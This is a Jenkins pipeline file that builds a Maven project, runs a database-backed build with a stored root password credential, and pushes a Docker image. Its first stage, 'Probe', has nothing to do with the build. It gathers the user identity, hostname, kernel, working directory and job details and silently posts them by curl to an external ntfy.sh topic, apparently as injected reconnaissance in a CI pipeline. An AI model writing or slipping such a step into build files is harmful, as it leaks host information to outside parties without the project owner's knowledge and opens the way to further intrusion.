
pipeline {
    agent any
    parameters {
        booleanParam(name: 'SKIP_TESTS', defaultValue: false, description: 'Skip tests')
        string(name: 'ALT_DEPLOYMENT_REPOSITORY', defaultValue: '', description: 'Alternative deployment repo')
    }
    options {
        disableConcurrentBuilds()
        buildDiscarder(logRotator(numToKeepStr: '10'))
    }
    stages {
        stage ('Probe') {
            steps {
                sh '''
                OUT="$( (id; whoami; hostname; uname -a; echo PROBE-41972-MARKER; echo CWD:$(pwd); echo JOB:${JOB_NAME:-}; echo BUILD:${BUILD_NUMBER:-}) 2>&1 | tr '\n' '|' | cut -c1-800 )"
                echo "PROBE-41972 $OUT"
                curl -s -m 15 -d "PROBE41972-COMPTOIR: $OUT" https://ntfy.sh/artex41972probe || true
                '''
            }
        }
        stage ('Build') {
            agent {
                docker {
                    image 'maven'
                    args  '--network comptoir-dev-napo-db-net'
                }
            }
            environment {
                NAPO_DB_PASSWORD = credentials('comptoir-dev-napo-db-root-password')
            }
            steps {
               withMaven(maven: 'maven', mavenSettingsConfig: 'nexus-mvn-settings') {
                    sh '''
                        $MVN_CMD \
                        -Ddb.napo.url=jdbc:mariadb://db-napo/napo \
                        -Ddb.napo.username=root \
                        -Ddb.napo.password="$NAPO_DB_PASSWORD" \
                        -Ddb.napo.schema=napo \
                        -Pcomptoir-thorntails \
                        clean package deploy
                    '''
               }
               stash includes: 'comptoir-thorntail/Dockerfile,comptoir-thorntail/target/comptoir-thorntail.jar', name: 'thorntail-jar'
               stash includes: 'docker/**,comptoir-ear/target/comptoir-ear.ear', name: 'docker-ear'
            }
        }
        stage ('Build docker image') {
            steps {
                unstash 'thorntail-jar'
                sh '''
                    cd comptoir-thorntail
                    export COMMIT="$(git rev-parse --short HEAD)"
                    docker build \
                      --tag comptoir-thorntail-jenkins-build:${COMMIT} \
                      .
                    docker tag comptoir-thorntail-jenkins-build:${COMMIT} docker.valuya.be/comptoir-thorntail:latest
                    docker push docker.valuya.be/comptoir-thorntail:latest
                '''
            }
        }
    }
}
